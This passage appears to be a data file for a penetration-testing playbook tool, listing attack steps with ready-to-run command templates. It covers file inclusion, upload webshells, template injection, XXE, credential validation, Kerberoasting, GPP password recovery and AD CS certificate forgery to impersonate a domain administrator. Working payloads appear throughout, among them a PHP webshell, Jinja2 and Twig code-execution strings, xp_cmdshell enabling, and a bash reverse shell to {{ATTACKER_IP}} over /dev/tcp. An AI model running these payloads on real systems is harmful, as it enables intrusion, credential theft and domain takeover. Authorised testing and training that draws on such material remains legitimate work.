              },
            ],
          },
        ],
      },
      {
        id: 'foothold-web-fileaccess',
        phaseId: 'phase-03-foothold',
        title: 'File Inclusion & Upload to Webshell',
        description: 'Turn file-read and file-write primitives (LFI/RFI, arbitrary upload) into code execution on the web server.',
        items: [
          {
            id: 'foothold-web-lfi',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-fileaccess',
            title: 'Local File Inclusion → RCE',
            purpose: 'Read sensitive files through include()/path parameters, then escalate to code execution via log poisoning, PHP wrappers, or session files.',
            priority: 'high',
            prerequisites: ['A parameter that loads a file/page/template (page=, file=, lang=, template=, view=)'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['curl', 'ffuf', 'burpsuite', 'liffy'],
            commands: [
              {
                title: 'Baseline File Read',
                command: "curl -s 'http://{{TARGET}}/?page=../../../../etc/passwd' ; curl -s 'http://{{TARGET}}/?page=....//....//....//etc/passwd'",
                description: 'Confirm traversal; try nested ....// to defeat naive ../ stripping. On Windows target C:\\Windows\\win.ini.',
              },
              {
                title: 'PHP Wrapper Source Disclosure',
                command: "curl -s 'http://{{TARGET}}/?page=php://filter/convert.base64-encode/resource=index.php' | base64 -d",
                description: 'Exfiltrate PHP source (DB creds, hidden endpoints) without executing it.',
              },
              {
                title: 'LFI to RCE via data:// or Log Poisoning',
                command: "curl -s 'http://{{TARGET}}/?page=data://text/plain,<?php system($_GET[c]);?>&c=id'",
                description: 'If allow_url_include is on, data:// runs inline PHP. Otherwise poison /var/log/apache2/access.log via a crafted User-Agent and include it.',
              },
              {
                title: 'FUZZ for Includable Files',
                command: "ffuf -u 'http://{{TARGET}}/?page=FUZZ' -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -fs 0",
                description: 'Spray a curated LFI payload list to find working traversal and wrapper combinations.',
              },
            ],
            whatToLookFor: [
              'Contents of /etc/passwd, web.config, or application source in the response',
              'Writable/readable log files, PHP session paths, or /proc/self/environ for poisoning',
              'allow_url_include / allow_url_fopen enabling data:// and RFI',
            ],
            possibleFindings: [
              { id: 'f-lfi-vuln', title: 'Local File Inclusion Confirmed', type: 'lfi-vuln' },
              { id: 'f-lfi-source', title: 'Source / Config Disclosed', type: 'valid-credential' },
              { id: 'f-lfi-rce', title: 'LFI Escalated to RCE', type: 'web-rce' },
            ],
            nextSteps: [
              {
                title: 'Harvest Disclosed Credentials',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Reuse DB/app credentials recovered from source or config files',
              },
              {
                title: 'Triage the Shell',
                targetPhaseId: 'phase-07-win-foothold',
                reason: 'Begin host enumeration once code execution is achieved',
              },
            ],
          },
          {
            id: 'foothold-web-upload',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-fileaccess',
            title: 'Arbitrary File Upload → Webshell',
            purpose: 'Bypass upload filters to plant a server-side script (webshell) and obtain command execution in the web root.',
            priority: 'high',
            prerequisites: ['An upload feature (avatar, document, import, attachment) with a reachable storage path'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['curl', 'burpsuite', 'weevely'],
            commands: [
              {
                title: 'Generate a Webshell',
                command: "echo '<?php system($_GET[\"c\"]); ?>' > shell.php   # or: weevely generate <pass> shell.php",
                description: 'Minimal PHP webshell; use .phtml/.php5/.phar or language-appropriate (.aspx, .jsp) depending on the stack.',
              },
              {
                title: 'Common Filter Bypasses',
                command: "# shell.php.jpg | shell.pHp | shell.php%00.jpg | double ext | magic bytes GIF89a; | Content-Type: image/png",
                description: 'Rotate extension, case, null-byte, double-extension, magic-byte, and MIME tricks against the validator.',
              },
              {
                title: 'Trigger & Execute',
                command: "curl -s 'http://{{TARGET}}/uploads/shell.php?c=id'",
                description: 'Locate the upload path (often /uploads, /files, /images) then call the shell with a command.',
              },
              {
                title: 'Upgrade to Reverse Shell',
                command: "curl -s 'http://{{TARGET}}/uploads/shell.php' --data-urlencode 'c=bash -c \"bash -i >& /dev/tcp/{{ATTACKER_IP}}/443 0>&1\"'",
                description: 'Catch with nc -lvnp 443 to move from command execution to an interactive shell.',
              },
            ],
            whatToLookFor: [
              'HTTP 200 and a predictable storage URL for the uploaded file',
              'Which checks are enforced (extension, MIME, magic bytes, size) and which can be bypassed',
              'Alternate executable extensions the web server maps (.phtml, .phar, .asp, .aspx, .jsp)',
            ],
            possibleFindings: [
              { id: 'f-upload-vuln', title: 'Unrestricted File Upload', type: 'file-upload-vuln' },
              { id: 'f-webshell', title: 'Webshell Deployed', type: 'webshell-uploaded' },
              { id: 'f-upload-rce', title: 'Web RCE via Upload', type: 'web-rce' },
            ],
            nextSteps: [
              {
                title: 'Triage the Web Shell',
                targetPhaseId: 'phase-07-win-foothold',
                reason: 'Stabilise and enumerate the host from the planted shell',
              },
              {
                title: 'Hunt Credentials on the Host',
                targetItemId: 'cred-attack-hunting',
                reason: 'Search application config and OS for reusable secrets',
              },
            ],
          },
        ],
      },
      {
        id: 'foothold-web-template-xml',
        phaseId: 'phase-03-foothold',
        title: 'Template & XML Injection (SSTI / XXE)',
        description: 'Exploit server-side template rendering and XML parsers for code execution, file read, and SSRF.',
        items: [
          {
            id: 'foothold-web-ssti',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-template-xml',
            title: 'Server-Side Template Injection → RCE',
            purpose: 'Detect when user input is rendered by a template engine (Jinja2, Twig, Freemarker, Velocity) and escalate to command execution.',
            priority: 'high',
            prerequisites: ['Input reflected into a rendered page (profile names, search, email templates, error pages)'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['curl', 'burpsuite', 'tplmap'],
            commands: [
              {
                title: 'Polyglot Detection Probe',
                command: "# submit:  ${{7*7}}  and  {{7*7}}  and  <%= 7*7 %>  and  #{7*7}",
                description: 'A reflected 49 indicates template evaluation; which payload fires identifies the engine.',
              },
              {
                title: 'Jinja2 (Python) RCE',
                command: "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}",
                description: 'Classic Jinja2 sandbox escape to OS command execution.',
              },
              {
                title: 'Twig (PHP) RCE',
                command: "{{ ['id']|filter('system') }}",
                description: 'Twig filter abuse to invoke system(). Freemarker: <#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}.',
              },
              {
                title: 'tplmap Automated',
                command: "tplmap -u 'http://{{TARGET}}/page?name=John' --os-shell",
                description: 'Automatically fingerprint the engine and attempt an OS shell.',
              },
            ],
            whatToLookFor: [
              'Arithmetic payloads evaluated (7*7 → 49) rather than echoed literally',
              'Which engine responds (dictates the exploit payload)',
              'Command output returned inline, confirming RCE',
            ],
            possibleFindings: [
              { id: 'f-ssti-vuln', title: 'SSTI Confirmed', type: 'ssti-vuln' },
              { id: 'f-ssti-rce', title: 'Web RCE via SSTI', type: 'web-rce' },
            ],
            nextSteps: [
              {
                title: 'Triage the Shell',
                targetPhaseId: 'phase-07-win-foothold',
                reason: 'Enumerate the host once template RCE is achieved',
              },
            ],
          },
          {
            id: 'foothold-web-xxe',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-template-xml',
            title: 'XML External Entity (XXE) → File Read / SSRF',
            purpose: 'Abuse an XML parser that resolves external entities to read local files, reach internal services (SSRF), or exfiltrate data out-of-band.',
            priority: 'medium',
            prerequisites: ['An endpoint that accepts XML (SOAP, SAML, file import, API with Content-Type: application/xml)'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['curl', 'burpsuite'],
            commands: [
              {
                title: 'Classic In-Band File Read',
                command: "# body:\n# <?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
                description: 'Define an external entity pointing at a local file and reference it where the response echoes the value.',
              },
              {
                title: 'Send the Payload',
                command: "curl -s -X POST 'http://{{TARGET}}/api/xml' -H 'Content-Type: application/xml' --data-binary @xxe.xml",
                description: 'Submit the crafted XML; the targeted file content appears in the reflected element.',
              },
              {
                title: 'SSRF to Internal Service',
                command: "# <!ENTITY x SYSTEM \"http://127.0.0.1:8080/admin\">   or cloud metadata http://169.254.169.254/latest/meta-data/",
                description: 'Swap the file:// URI for an internal http:// target to pivot through the server.',
              },
              {
                title: 'Blind OOB Exfiltration',
                command: "# host an external DTD on your box, reference it to leak file contents via a parameterised entity to your server",
                description: 'Use when the response is not reflected; the parser calls back to your DTD with the data.',
              },
            ],
            whatToLookFor: [
              'File contents (/etc/passwd, win.ini) reflected in the XML response',
              'SSRF reachability of 127.0.0.1 services and cloud metadata endpoints',
              'Out-of-band callbacks to your listener for blind cases',
            ],
            possibleFindings: [
              { id: 'f-xxe-vuln', title: 'XXE Confirmed', type: 'xxe-vuln' },
              { id: 'f-xxe-source', title: 'Internal File / Config Disclosed', type: 'valid-credential' },
            ],
            nextSteps: [
              {
                title: 'Pivot via SSRF',
                targetItemId: 'perhost-http-tech',
                reason: 'Enumerate internal-only services exposed through the XXE/SSRF primitive',
              },
            ],
          },
        ],
      },
      {
        id: 'foothold-web-authz',
        phaseId: 'phase-03-foothold',
        title: 'Access Control & Authorization Bypass',
        description: 'Reach data and functionality the application should restrict — horizontal/vertical escalation without a memory-corruption bug.',
        items: [
          {
            id: 'foothold-web-idor',
            phaseId: 'phase-03-foothold',
            categoryId: 'foothold-web-authz',
            title: 'IDOR, Forced Browsing & Parameter Tampering',
            purpose: 'Manipulate identifiers, roles, and hidden endpoints to access other users’ data or administrative functions.',
            priority: 'medium',
            prerequisites: ['Authenticated or semi-authenticated access, or object references in requests (id=, uuid, user=, role=)'],
            conditions: {
              requiresPorts: [80, 443, 8080, 8443, 8000, 8888],
              requiresServices: ['http', 'https', 'http-proxy', 'http-alt'],
            },
            tools: ['burpsuite', 'curl', 'ffuf'],
            commands: [
              {
                title: 'Horizontal IDOR Sweep',
                command: "ffuf -u 'http://{{TARGET}}/api/invoice/FUZZ' -H 'Cookie: session={{SESSION}}' -w <(seq 1 500) -mc 200 -fr 'Not authorized'",
                description: 'Enumerate object IDs you should not own; 200s for others’ records confirm IDOR.',
              },
              {
                title: 'Vertical Escalation / Role Tamper',
                command: "# change role=user→role=admin, isAdmin:false→true in body/JWT/cookie; or browse /admin, /manage, /api/admin directly",
                description: 'Test whether privileged endpoints and parameters are enforced server-side.',
              },
              {
                title: 'Forced Browsing to Hidden Functions',
                command: "ffuf -u 'http://{{TARGET}}/FUZZ' -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -H 'Cookie: session={{SESSION}}' -mc 200,302,403",
                description: 'Discover admin/debug/dev endpoints that lack authorization checks.',
              },
            ],
            whatToLookFor: [
              'Other users’ records returned by incrementing/altering IDs or UUIDs',
              'Admin functionality reachable by low-privilege users or direct URL',
              'Client-side-only access control (hidden buttons, role flags) enforced nowhere else',
            ],
            possibleFindings: [
              { id: 'f-idor-vuln', title: 'Broken Access Control (IDOR)', type: 'idor-vuln' },
              { id: 'f-authz-admin', title: 'Privileged Function Reached', type: 'web-admin-portal' },
            ],
            nextSteps: [
              {
                title: 'Chain to Account Takeover or Data Export',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Harvest other users’ credentials/tokens exposed via broken access control',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 04: CREDENTIAL MANAGEMENT
  // ==========================================================================
  {
    id: 'phase-04-cred-mgmt',
    number: 4,
    numberStr: '04',
    title: 'Credential Management',
    shortTitle: 'Credential Mgmt',
    description: 'Systematically validate discovered credentials against SMB, WinRM, RDP, WMI, MSSQL, SSH, and LDAP to determine access levels.',
    iconName: 'KeyRound',
    categories: [
      {
        id: 'cred-mgmt-services',
        phaseId: 'phase-04-cred-mgmt',
        title: 'Multi-Protocol Credential Validation',
        description: 'Map which network services accept discovered usernames and passwords/hashes.',
        items: [
          {
            id: 'cred-mgmt-validate',
            phaseId: 'phase-04-cred-mgmt',
            categoryId: 'cred-mgmt-services',
            title: 'Systematic Credential Validation',
            purpose: 'Determine where discovered credentials work, whether the account has administrative rights (Pwn3d!), and whether Pass-The-Hash is permitted.',
            priority: 'high',
            prerequisites: ['At least one candidate username + password or NTLM hash'],
            conditions: {
              requiresCredentials: true,
            },
            tools: ['netexec'],
            commands: [
              {
                title: 'Validate against SMB',
                command: "nxc smb {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}'",
                description: 'Test SMB authentication (checks for Pwn3d! indicating local administrator privileges).',
              },
              {
                title: 'Validate against WinRM',
                command: "nxc winrm {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}'",
                description: 'Check if user is a member of Remote Management Users or Administrators.',
              },
              {
                title: 'Validate against LDAP',
                command: "nxc ldap {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}'",
                description: 'Verify domain user authentication against Active Directory LDAP.',
              },
              {
                title: 'Validate against MSSQL',
                command: "nxc mssql {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -d {{DOMAIN|corp.local}}",
                description: 'Test Windows integrated authentication to SQL Server database.',
              },
            ],
            whatToLookFor: [
              '[+] (Success) vs [-] (Logon failure)',
              '(Pwn3d!) badge indicating Local Administrator or Administrator group membership',
            ],
            possibleFindings: [
              { id: 'f-admin-access', title: 'Local Administrator Rights Confirmed', type: 'local-admin-access' },
              { id: 'f-winrm-access', title: 'Interactive WinRM Access Confirmed', type: 'winrm-access' },
            ],
            nextSteps: [
              {
                title: 'Launch Interactive WinRM Session',
                targetItemId: 'cred-mgmt-winrm',
                reason: 'Spawn interactive remote shell if WinRM is valid',
              },
              {
                title: 'Execute BloodHound Collection',
                targetItemId: 'ad-enum-bloodhound',
                reason: 'Collect domain graph data using validated domain account',
              },
            ],
          },
          {
            id: 'cred-mgmt-winrm',
            phaseId: 'phase-04-cred-mgmt',
            categoryId: 'cred-mgmt-services',
            title: 'WinRM Interactive Shell Access',
            purpose: 'Establish fully interactive PowerShell remote session on target using Evil-WinRM.',
            priority: 'high',
            prerequisites: ['WinRM authentication confirmed valid for user'],
            conditions: {
              requiresPorts: [5985, 5986],
              requiresCredentials: true,
            },
            tools: ['evil-winrm'],
            commands: [
              {
                title: 'Evil-WinRM Password Login',
                command: "evil-winrm -i {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}'",
                description: 'Connect to WinRM endpoint with plaintext password.',
              },
              {
                title: 'Evil-WinRM Pass-The-Hash Login',
                command: "evil-winrm -i {{TARGET}} -u '{{USERNAME}}' -H '{{HASH}}'",
                description: 'Connect using NTLM hash without knowing plaintext password.',
              },
            ],
            whatToLookFor: [
              '*Evil-WinRM* PS C:\\Users\\... prompt established',
            ],
            possibleFindings: [
              { id: 'f-shell-obtained', title: 'Interactive Shell Established', type: 'shell-obtained' },
            ],
            nextSteps: [
              {
                title: 'Windows Foothold Triaging (whoami /priv)',
                targetItemId: 'win-foot-whoami',
                reason: 'Perform initial host triage upon obtaining shell',
              },
            ],
          },
          {
            id: 'cred-mgmt-mssql',
            phaseId: 'phase-04-cred-mgmt',
            categoryId: 'cred-mgmt-services',
            title: 'MSSQL Remote Code Execution (xp_cmdshell)',
            purpose: 'Connect to MSSQL database and execute OS commands via sp_configure xp_cmdshell.',
            priority: 'high',
            prerequisites: ['MSSQL credentials confirmed'],
            conditions: {
              requiresPorts: [1433],
              requiresCredentials: true,
            },
            tools: ['impacket-mssqlclient'],
            commands: [
              {
                title: 'Connect with impacket-mssqlclient',
                command: "impacket-mssqlclient {{DOMAIN|}}{{DOMAIN|\\}}{{USERNAME}}:'{{PASSWORD}}'@{{TARGET}} -windows-auth",
                description: 'Interactive SQL query shell with automatic command execution support.',
              },
              {
                title: 'Enable & Execute xp_cmdshell',
                command: "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami';",
                description: 'Enable xp_cmdshell procedure and test command execution.',
              },
            ],
            whatToLookFor: [
              'Output: nt service\\mssql$..., nt authority\\system, or domain service account',
            ],
            nextSteps: [
              {
                title: 'Catch Reverse Shell from MSSQL',
                targetItemId: 'win-privesc-tokens',
                reason: 'Service accounts running MSSQL almost always possess SeImpersonatePrivilege',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 05: AD ENUMERATION
  // ==========================================================================
  {
    id: 'phase-05-ad-enum',
    number: 5,
    numberStr: '05',
    title: 'Active Directory Enumeration',
    shortTitle: 'AD Enumeration',
    description: 'Enumerate Domain Users, Groups, Service Principal Names (SPNs), ACL permissions, GPOs, Trusts, Delegation, AD CS, and BloodHound graphs.',
    iconName: 'Network',
    categories: [
      {
        id: 'ad-enum-core',
        phaseId: 'phase-05-ad-enum',
        title: 'Users, Groups & SPNs',
        description: 'Enumerate high-value targets, domain admins, service accounts, and description fields.',
        items: [
          {
            id: 'ad-enum-users',
            phaseId: 'phase-05-ad-enum',
            categoryId: 'ad-enum-core',
            title: 'Domain Users & Description Secrets',
            purpose: 'Query LDAP for all active domain accounts, admin accounts, and passwords accidentally stored in User Description or Comment attributes.',
            priority: 'high',
            prerequisites: ['Valid domain credentials'],
            conditions: {
              requiresDomainCredentials: true,
            },
            tools: ['netexec', 'ldapsearch', 'bloodyAD'],
            commands: [
              {
                title: 'NetExec Dump All Domain Users & Passwords in Description',
                command: "nxc ldap {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --users",
                description: 'List domain users and flag passwords in descriptions.',
              },
              {
                title: 'Enumerate Domain Admins and Enterprise Admins',
                command: "nxc ldap {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --groups 'Domain Admins'",
                description: 'Identify all members of Tier-0 privileged groups.',
              },
            ],
            whatToLookFor: [
              'Cleartext passwords in description attributes (e.g. "Password reset: Summer2023")',
              'Domain Admins and Enterprise Admins group membership',
            ],
            nextSteps: [
              {
                title: 'Kerberoasting on Service Accounts',
                targetItemId: 'ad-enum-spns',
                reason: 'Extract SPN tickets for offline cracking',
              },
            ],
          },
          {
            id: 'ad-enum-spns',
            phaseId: 'phase-05-ad-enum',
            categoryId: 'ad-enum-core',
            title: 'SPN Enumeration & Kerberoasting Candidates',
            purpose: 'Identify user accounts assigned Service Principal Names (SPNs) for services like MSSQL, HTTP, and CIFS.',
            priority: 'high',
            prerequisites: ['Valid domain user credentials'],
            conditions: {
              requiresDomainCredentials: true,
              requiresPorts: [88],
            },
            tools: ['impacket-GetUserSPNs', 'netexec'],
            commands: [
              {
                title: 'List All Kerberoastable Service Accounts',
                command: "impacket-GetUserSPNs '{{DOMAIN|corp.local}}/{{USERNAME}}':'{{PASSWORD}}' -dc-ip {{TARGET}}",
                description: 'List user accounts with SPNs without requesting tickets yet.',
              },
              {
                title: 'Request TGS Tickets (Kerberoasting)',
                command: "impacket-GetUserSPNs '{{DOMAIN|corp.local}}/{{USERNAME}}':'{{PASSWORD}}' -dc-ip {{TARGET}} -request -outputfile kerberoast.hashes",
                description: 'Extract TGS hashes to file for offline Hashcat cracking.',
              },
            ],
            whatToLookFor: [
              'Service accounts (e.g., sqlservice, svc_backup, iis_svc)',
              'Service accounts that belong to Domain Admins or high-privilege groups',
            ],
            possibleFindings: [
              { id: 'f-spn-discovered', title: 'SPN / Service Accounts Discovered', type: 'spn-discovered' },
            ],
            nextSteps: [
              {
                title: 'Crack Kerberoast Hashes Offline',
                targetItemId: 'cred-attack-kerberoast',
                reason: 'Crack recovered TGS hashes using Hashcat',
              },
            ],
          },
        ],
      },
      {
        id: 'ad-enum-bloodhound-adcs',
        phaseId: 'phase-05-ad-enum',
        title: 'BloodHound & AD CS',
        description: 'Graph ACL attack paths, unconstrained delegation, and Active Directory Certificate Services vulnerabilities (ESC1-ESC8).',
        items: [
          {
            id: 'ad-enum-bloodhound',
            phaseId: 'phase-05-ad-enum',
            categoryId: 'ad-enum-bloodhound-adcs',
            title: 'BloodHound Graph Ingestion',
            purpose: 'Collect all domain relationships, ACL permissions, group memberships, session data, and delegation properties for graph analysis.',
            priority: 'high',
            prerequisites: ['Valid domain credentials'],
            conditions: {
              requiresDomainCredentials: true,
            },
            repeatable: true,
            repeatTriggers: ['new-credential', 'new-host', 'new-subnet'],
            tools: ['bloodhound-python', 'bloodhound'],
            commands: [
              {
                title: 'Collect BloodHound Data via Python Collector',
                command: "bloodhound-python -u '{{USERNAME}}' -p '{{PASSWORD}}' -d {{DOMAIN|corp.local}} -dc {{TARGET}} -c All --zip",
                description: 'Dump all AD graph relationships into timestamped zip archive for BloodHound GUI.',
              },
            ],
            whatToLookFor: [
              'Shortest Paths to Domain Admins',
              'GenericAll, GenericWrite, WriteDacl, WriteOwner on privileged groups or users',
              'Constrained and Unconstrained Delegation paths',
            ],
            possibleFindings: [
              { id: 'f-bloodhound-complete', title: 'BloodHound Data Collected', type: 'bloodhound-collected' },
              { id: 'f-acl-path', title: 'Abusable ACL Path Discovered', type: 'abusable-acl-path' },
            ],
            nextSteps: [
              {
                title: 'Audit Active Directory Certificate Services (AD CS)',
                targetItemId: 'ad-enum-adcs',
                reason: 'Check for misconfigured certificate templates (ESC1-ESC8)',
              },
            ],
          },
          {
            id: 'ad-enum-adcs',
            phaseId: 'phase-05-ad-enum',
            categoryId: 'ad-enum-bloodhound-adcs',
            title: 'AD CS Vulnerability Audit (Certipy)',
            purpose: 'Scan Active Directory Certificate Services for vulnerable certificate templates permitting instant Domain Admin impersonation.',
            priority: 'high',
            prerequisites: ['Valid domain user credentials'],
            conditions: {
              requiresDomainCredentials: true,
            },
            tools: ['certipy-ad'],
            commands: [
              {
                title: 'Certipy Find Vulnerable Certificate Templates',
                command: "certipy find -u '{{USERNAME}}@{{DOMAIN|corp.local}}' -p '{{PASSWORD}}' -dc-ip {{TARGET}} -vulnerable -stdout",
                description: 'Check for ESC1, ESC2, ESC3, ESC4, ESC8 vulnerabilities.',
              },
            ],
            whatToLookFor: [
              '[!] ESC1: Enrollee Supplies Subject & Client Authentication enabled',
              '[!] ESC8: NTLM Relay to AD CS HTTP Web Enrollment endpoints',
            ],
            possibleFindings: [
              { id: 'f-adcs-esc1', title: 'AD CS ESC1 Misconfiguration Discovered', type: 'adcs-esc1' },
            ],
            nextSteps: [
              {
                title: 'Request Certificate & Forge Admin Ticket (Certipy req)',
                targetItemId: 'cred-attack-adcs-esc1',
                reason: 'Impersonate Domain Administrator via vulnerable certificate template',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 06: CREDENTIAL ATTACKS
  // ==========================================================================
  {
    id: 'phase-06-cred-attacks',
    number: 6,
    numberStr: '06',
    title: 'Credential Attacks',
    shortTitle: 'Credential Attacks',
    description: 'Execute Kerberoasting, AS-REP roasting cracking, SYSVOL/GPO password searches, web backup hunting, and offline hash recovery.',
    iconName: 'Key',
    categories: [
      {
        id: 'cred-attack-kerb',
        phaseId: 'phase-06-cred-attacks',
        title: 'Kerberoasting & Cracking',
        description: 'Crack service account TGS Kerberos tickets offline.',
        items: [
          {
            id: 'cred-attack-kerberoast',
            phaseId: 'phase-06-cred-attacks',
            categoryId: 'cred-attack-kerb',
            title: 'Offline Kerberoast Cracking (Hashcat)',
            purpose: 'Perform dictionary and mask attacks against Kerberos TGS ticket hashes to recover plaintext service account passwords.',
            priority: 'high',
            prerequisites: ['TGS ticket hashes recovered from SPN enumeration'],
            conditions: {
              requiresFindings: ['spn-discovered'],
            },
            playbookId: 'kerberos',
            relationships: [
              {
                type: 'requires',
                findingType: 'spn-discovered',
                description: 'Requires discovered service principal account (SPN)',
              },
              {
                type: 'enables',
                targetItemId: 'cred-mgmt-validate',
                description: 'Enables credential validation across SMB, WinRM, and LDAP upon cracking password',
              },
              {
                type: 'triggers',
                description: 'Triggers credential validation and lateral movement rules',
              },
            ],
            tools: ['hashcat', 'john'],
            commands: [
              {
                title: 'Hashcat Kerberos 5 TGS Cracking (Mode 13100)',
                command: "hashcat -m 13100 kerberoast.hashes /usr/share/wordlists/rockyou.txt -o cracked_spn.txt",
                description: 'Crack Kerberoast hashes using wordlist.',
              },
              {
                title: 'Display Cracked Plaintext Passwords',
                command: "hashcat -m 13100 kerberoast.hashes --show",
                description: 'Show cracked plaintext credentials from hashcat potfile.',
              },
            ],
            whatToLookFor: [
              'Plaintext passwords for service accounts (e.g. sqlservice:Database2021!)',
            ],
            possibleFindings: [
              { id: 'f-service-cred-cracked', title: 'Service Account Password Cracked', type: 'service-cred-cracked' },
            ],
            nextSteps: [
              {
                title: 'Validate Service Account Credentials Across Network',
                targetItemId: 'cred-mgmt-validate',
                reason: 'Check where cracked service account can log in',
              },
            ],
          },
        ],
      },
      {
        id: 'cred-attack-sysvol',
        phaseId: 'phase-06-cred-attacks',
        title: 'SYSVOL & GPO Password Hunting',
        description: 'Search domain SYSVOL share for Group Policy Preferences passwords and scripts.',
        items: [
          {
            id: 'cred-attack-hunting',
            phaseId: 'phase-06-cred-attacks',
            categoryId: 'cred-attack-sysvol',
            title: 'GPP cpassword & SYSVOL Script Hunting',
            purpose: 'Search domain SYSVOL share for Groups.xml, Services.xml, and scripts containing legacy GPP cpassword attributes.',
            priority: 'high',
            prerequisites: ['Read access to Domain Controller SYSVOL share'],
            conditions: {
              requiresPorts: [445],
            },
            tools: ['netexec', 'gpp-decrypt'],
            commands: [
              {
                title: 'NetExec Search SYSVOL for GPP Passwords',
                command: "nxc smb {{TARGET}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M gpp_password",
                description: 'Automated extraction and decryption of cpassword attributes in SYSVOL.',
              },
              {
                title: 'Search SYSVOL for Scripts and Configs',
                command: "smbclient //{{TARGET}}/sysvol -U '{{USERNAME}}%{{PASSWORD}}' -c 'prompt OFF; recurse ON; mget *.vbs *.bat *.ps1 *.xml'",
                description: 'Download scripts distributed via GPO to workstations.',
              },
            ],
            whatToLookFor: [
              'cpassword="..." in Groups.xml (decrypted instantly with known Microsoft AES key)',
              'Hardcoded credentials in startup/login scripts',
            ],
            nextSteps: [
              {
                title: 'Validate Recovered Administrative Credentials',
                targetItemId: 'cred-mgmt-validate',
                reason: 'GPP passwords frequently belong to local Administrator accounts',
              },
            ],
          },
        ],
      },
      {
        id: 'cred-attack-adcs-exploit',
        phaseId: 'phase-06-cred-attacks',
        title: 'AD CS Certificate Forgery (ESC1)',
        description: 'Request client authentication certificate impersonating Domain Administrator.',
        items: [
          {
            id: 'cred-attack-adcs-esc1',
            phaseId: 'phase-06-cred-attacks',
            categoryId: 'cred-attack-adcs-exploit',
            title: 'Impersonate Domain Admin via Certipy (ESC1)',
            purpose: 'Submit certificate enrollment request specifying Administrator as Subject Alternative Name (SAN) and obtain TGT ticket.',
            priority: 'high',
            prerequisites: ['ESC1 template discovered in Phase 05'],
            conditions: {
              requiresFindings: ['adcs-esc1'],
            },
            tools: ['certipy-ad'],
            commands: [
              {
                title: 'Request Certificate Impersonating Administrator',
                command: "certipy req -u '{{USERNAME}}@{{DOMAIN|corp.local}}' -p '{{PASSWORD}}' -ca '{{DOMAIN}}-CA' -template 'VulnerableTemplate' -upn 'administrator@{{DOMAIN|corp.local}}' -dc-ip {{TARGET}}",
                description: 'Enroll in vulnerable template with administrator UPN SAN.',
              },
              {
                title: 'Authenticate with Certificate and Retrieve Administrator NT Hash / TGT',
                command: "certipy auth -pfx administrator.pfx -dc-ip {{TARGET}}",
                description: 'Exchange forged certificate for Kerberos TGT and NT hash for Administrator.',
              },
            ],
            whatToLookFor: [
              'Got TGT for administrator@corp.local',
              'Administrator NT hash recovered: aad3b435b51404ee...:31d6cfe0d16ae931b73c59d7e0c089c0',
            ],
            possibleFindings: [
              { id: 'f-domain-admin-obtained', title: 'Domain Administrator Access Acquired', type: 'domain-admin' },
            ],
            nextSteps: [
              {
                title: 'DCSync Entire Domain (Post-Exploitation)',
                targetItemId: 'post-exploit-dcsync',
                reason: 'Dump all domain password hashes using Domain Admin rights',
              },
            ],
          },
        ],
      },
    ],
  },

  // ==========================================================================
  // PHASE 07: WINDOWS FOOTHOLD
  // ==========================================================================
  {
    id: 'phase-07-win-foothold',
    number: 7,
    numberStr: '07',
    title: 'Windows Foothold',
    shortTitle: 'Windows Foothold',
    description: 'Internal situational awareness upon acquiring first Windows shell: whoami, privileges, groups, OS build, patches, and network sockets.',
    iconName: 'Laptop',
    categories: [
      {
        id: 'win-foot-identity',
        phaseId: 'phase-07-win-foothold',
        title: 'Identity, Privileges & System Profile',
        description: 'Identify running user account, assigned token privileges, group memberships, and system architecture.',
        items: [
          {
            id: 'win-foot-whoami',
            phaseId: 'phase-07-win-foothold',
            categoryId: 'win-foot-identity',
            title: 'Triage Identity & Token Privileges',
            purpose: 'Quickly determine privileges (SeImpersonate, SeBackup, SeDebug) and group memberships of the current shell context.',
            priority: 'high',
            prerequisites: ['Interactive Windows command shell or PowerShell session'],
            conditions: {
              requiresShell: true,
              requiresOs: ['windows'],
            },
            tools: ['cmd.exe', 'powershell.exe'],
            commands: [
              {
                title: 'whoami /all (Comprehensive User Context)',
                command: 'whoami /all',
                description: 'Displays current user SID, group memberships, and enabled/disabled token privileges.',
              },
              {
                title: 'System Information & Hotfixes',
                command: 'systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Hotfix(s)"',
                description: 'Verify exact Windows build and installed security patches.',
              },
            ],
            whatToLookFor: [
              'SeImpersonatePrivilege: Enabled (Instant SYSTEM via Potato exploits)',
